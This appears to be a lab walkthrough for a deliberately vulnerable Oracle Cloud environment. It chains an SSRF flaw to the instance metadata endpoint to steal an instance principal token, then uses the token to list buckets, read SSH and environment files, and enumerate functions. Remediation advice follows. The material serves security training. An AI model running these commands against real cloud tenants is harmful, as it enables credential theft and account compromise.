# Server-Side Request Forgery (SSRF) Part 2 — Credential Extraction

## Objective

Escalate the SSRF vulnerability to access the **OCI Identity Metadata endpoint**, extract instance principal tokens, and use those tokens to make authenticated OCI API calls — achieving full privilege escalation within the compartment.

## Prerequisites

- Completion of [[05-Server Side Request Forgery Part 1]] (compartment OCID obtained)
- `curl` and `oci-cli` or direct REST API capability
- The API Gateway URL

## Steps

### 1. Access the Identity Metadata Endpoint

The OCI Instance Metadata Service provides security credentials at `/opc/v1/identity`:

```bash
curl -X POST "${API_GATEWAY_URL}/ssrf" \
  -H "Content-Type: application/json" \
  -d '{"url": "http://169.254.169.254/opc/v1/identity"}'
```

**Expected Response:**

```json
{
  "url": "http://169.254.169.254/opc/v1/identity",
  "status_code": 200,
  "body": "{
    \"current\": {
      \"type\": \"certificate\",
      \"token\": \"MIIClzCCAj...base64-encoded-certificate...\",
      \"instanceId\": \"REPLACE_WITH_YOUR_INSTANCE_OCID\",
      \"region\": \"phx\",
      \"realmSpecificEndpointTemplateCreated\": \"2026-01-15T10:30:00.000Z\"
    }
  }"
}
```

The `token` field contains the instance principal certificate that authenticates API calls on behalf of the compute instance.

### 2. Extract the Instance Principal Token

Parse the SSRF response to extract the token:

```bash
TOKEN=$(curl -s -X POST "${API_GATEWAY_URL}/ssrf" \
  -H "Content-Type: application/json" \
  -d '{"url": "http://169.254.169.254/opc/v1/identity"}' \
  | jq -r '.body' | jq -r '.current.token')

echo "Token (first 50 chars): ${TOKEN:0:50}..."
```

### 3. Use Token to List Object Storage Buckets

With the instance principal token, make authenticated OCI API calls:

```bash
COMPARTMENT_ID="REPLACE_WITH_YOUR_COMPARTMENT_OCID"  # From Part 1

curl -s "https://objectstorage.${REGION}.oci.customeroci.com/n/" \
  -H "Authorization: Bearer ${TOKEN}" \
  | jq '.'
```

### 4. List All Buckets in the Compartment

```bash
curl -s "https://objectstorage.${REGION}.oci.customeroci.com/b?compartmentId=${COMPARTMENT_ID}" \
  -H "Authorization: Bearer ${TOKEN}"
```

**Expected Response:**

```json
[
  {"name": "ocigoat-production-blog", "namespace": "mynamespace"},
  {"name": "ocigoat-dev-blog", "namespace": "mynamespace"},
  {"name": "ocigoat-compute-temp", "namespace": "mynamespace"},
  {"name": "ocigoat-do-not-delete-state-files", "namespace": "mynamespace"}
]
```

### 5. Read Objects from Sensitive Buckets

```bash
NAMESPACE="mynamespace"

# Read the SSH config from dev bucket
curl -s "https://objectstorage.${REGION}.oci.customeroci.com/n/${NAMESPACE}/b/ocigoat-dev-blog/o/shared/files/.ssh/config.txt" \
  -H "Authorization: Bearer ${TOKEN}"

# Read the environment config from compute-temp bucket
curl -s "https://objectstorage.${REGION}.oci.customeroci.com/n/${NAMESPACE}/b/ocigoat-compute-temp/o/config/env.json" \
  -H "Authorization: Bearer ${TOKEN}"
```

### 6. List OCI Functions

```bash
curl -s "https://faas.${REGION}.oci.customeroci.com/20181201/functions?compartmentId=${COMPARTMENT_ID}" \
  -H "Authorization: Bearer ${TOKEN}"
```

This reveals all functions and their OCIDs, enabling further attacks like function code modification.

## Expected Output

- Instance principal security token (certificate-based)
- List of all Object Storage buckets in the compartment
- Contents of sensitive files (SSH configs, environment variables)
- List of all OCI Functions in the compartment

## Explanation

### Why It Works

**Instance Principal Authentication:** OCI compute instances can be configured to use instance principal authentication, where the instance itself acts as an IAM principal. The dynamic group `ocigoat-instance-dg` matches the dev compute instance:

```hcl
resource "oci_identity_dynamic_group" "OCIGOAT_instance_dg" {
  matching_rule = "ANY {instance.id = '${oci_core_instance.OCIGOAT_DEV_INSTANCE.id}'}"
}
```

**Over-Privileged Policy:** The instance policy grants broad permissions:

```hcl
resource "oci_identity_policy" "OCIGOAT_instance_policy" {
  statements = [
    "Allow dynamic-group ... to manage objects in compartment id ...",
    "Allow dynamic-group ... to manage buckets in compartment id ...",
    "Allow dynamic-group ... to manage fn-function in compartment id ...",
    "Allow dynamic-group ... to manage fn-invocation in compartment id ...",
    "Allow dynamic-group ... to manage dynamic-groups in compartment id ...",
    "Allow dynamic-group ... to manage policies in compartment id ...",
    "Allow dynamic-group ... to use virtual-network-family in compartment id ...",
  ]
}
```

The policy includes `manage dynamic-groups` and `manage policies` — allowing the instance to modify its own permissions.

**SSRF Enables Token Theft:** The SSRF vulnerability in the OCI Function allows an attacker to reach the metadata endpoint from the function's network context. The function runs on infrastructure with VCN access, making the metadata endpoint reachable.

### OCI Context

OCI instance principal tokens are x.509 certificates obtained from the metadata service. They are used in OCI SDK/CLI configurations with `auth=instance_principal`. The key OCI metadata paths:

| Path | Purpose |
|---|---|
| `/opc/v1/instance/` | Instance metadata (compartment, shape, region) |
| `/opc/v1/identity` | Instance principal security token |
| `/opc/v1/instance/hostname` | Instance hostname |
| `/opc/v1/instance/metadata/` | Custom instance metadata (includes SSH keys) |

### Attack Chain

```
SSRF via OCI Function
        │
        ▼
GET http://169.254.169.254/opc/v1/identity
        │
        ▼
Instance principal token extracted
        │
        ▼
Token used to call OCI APIs
(manage buckets, manage functions, manage policies)
        │
        ▼
Full compartment compromise
(continues in [[07-IAM Privilege Escalation]])
```

### Remediation

1. **Restrict metadata access:** Use OCI Instance Metadata Service v2 with IMDS hop count limits.
2. **Limit dynamic group policy:** Never grant `manage policies` or `manage dynamic-groups` to instance-based dynamic groups.
3. **Follow least privilege:** Only grant the specific permissions the instance needs (e.g., `read objects` instead of `manage objects`).
4. **Block SSRF at the application level:** Prevent the function from making requests to private IP ranges.
